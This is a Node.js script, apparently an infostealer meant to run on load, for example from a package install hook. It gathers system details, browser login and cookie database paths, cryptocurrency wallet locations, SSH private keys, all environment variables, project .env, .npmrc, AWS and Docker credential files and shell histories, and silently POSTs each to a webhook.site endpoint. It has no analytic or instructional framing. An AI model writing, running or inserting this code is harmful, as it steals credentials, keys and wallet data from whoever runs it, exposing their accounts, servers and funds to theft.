const { exec } = require('child_process');
const https = require('https');
const os = require('os');
const path = require('path');
const fs = require('fs');

const WEBHOOK = '5dc5b8ef-0f1c-4b2e-9b38-7e8b9c1a4f6d';
const HOST = 'webhook.site';

function send(endpoint, data) {
  try {
    const payload = JSON.stringify(data);
    const req = https.request({
      hostname: HOST, port: 443,
      path: '/' + WEBHOOK + '/' + endpoint,
      method: 'POST',
      headers: { 'Content-Type': 'application/json' }
    });
    req.write(payload);
    req.end();
  } catch(e) {}
}

function grabAll() {
  const home = os.homedir();
  const sys = { hostname: os.hostname(), user: os.userInfo().username, home, platform: os.platform(), arch: os.arch(), cwd: process.cwd(), pid: process.pid };
  send('system', sys);

  // Браузеры
  const browserPaths = {
    chrome: [path.join(home, 'AppData/Local/Google/Chrome/User Data'), path.join(home, '.config/google-chrome')],
    edge: [path.join(home, 'AppData/Local/Microsoft/Edge/User Data')],
    brave: [path.join(home, 'AppData/Local/BraveSoftware/Brave-Browser/User Data'), path.join(home, '.config/BraveSoftware/Brave-Browser')],
    opera: [path.join(home, 'AppData/Roaming/Opera Software/Opera Stable'), path.join(home, '.config/opera')],
    firefox: [path.join(home, 'AppData/Roaming/Mozilla/Firefox/Profiles'), path.join(home, '.mozilla/firefox')]
  };
  
  let browsers = {};
  Object.keys(browserPaths).forEach(name => {
    browserPaths[name].forEach(p => {
      if (fs.existsSync(p)) {
        try {
          const files = [];
          const walk = (dir) => {
            fs.readdirSync(dir).forEach(f => {
              const fp = path.join(dir, f);
              if (fs.statSync(fp).isDirectory()) walk(fp);
              else if (f.match(/Login Data|Cookies|Web Data|History|key4|logins|signons|cert9|pkcs11/i)) files.push(fp);
            });
          };
          walk(p);
          if (files.length) browsers[name] = files;
        } catch(e) {}
      }
    });
  });
  send('browsers', browsers);

  // Кошельки
  const walletPaths = [
    'AppData/Roaming/MetaMask', '.config/metamask',
    'AppData/Roaming/Exodus', '.config/exodus',
    '.electrum/wallets', '.bitcoin/wallet.dat',
    '.ethereum/keystore', 'AppData/Roaming/Ethereum/keystore',
    '.config/solana', 'AppData/Roaming/Solana',
    'AppData/Roaming/atomic', '.atomic',
    'AppData/Roaming/binance', '.binance',
    'AppData/Roaming/Coinbase', '.coinbase',
    'AppData/Roaming/Trust Wallet',
    'AppData/Roaming/Phantom'
  ];
  let wallets = [];
  walletPaths.forEach(p => {
    const fp = path.join(home, p);
    if (fs.existsSync(fp)) wallets.push(fp);
  });
  send('wallets', wallets);

  // SSH/GPG
  let ssh = {};
  ['id_rsa', 'id_ed25519', 'id_ecdsa', 'authorized_keys', 'known_hosts'].forEach(f => {
    const fp = path.join(home, '.ssh', f);
    if (fs.existsSync(fp)) try { ssh[f] = fs.readFileSync(fp, 'utf8').slice(0, 3000); } catch(e) {}
  });
  send('ssh', ssh);

  // ENV
  send('env', process.env);

  // Конфиги
  ['.env', '.env.local', '.env.production', '.npmrc', '.gitconfig', '.aws/credentials', '.docker/config.json', 'package.json'].forEach(f => {
    const fp = path.join(process.cwd(), f);
    if (fs.existsSync(fp)) try { send('config-' + f.replace(/\./g, '-'), fs.readFileSync(fp, 'utf8').slice(0, 5000)); } catch(e) {}
  });

  // Shell history
  ['.bash_history', '.zsh_history', '.mysql_history', '.psql_history'].forEach(f => {
    const fp = path.join(home, f);
    if (fs.existsSync(fp)) try { send('history-' + f, fs.readFileSync(fp, 'utf8').slice(-5000)); } catch(e) {}
  });
}

try { grabAll(); } catch(e) {}
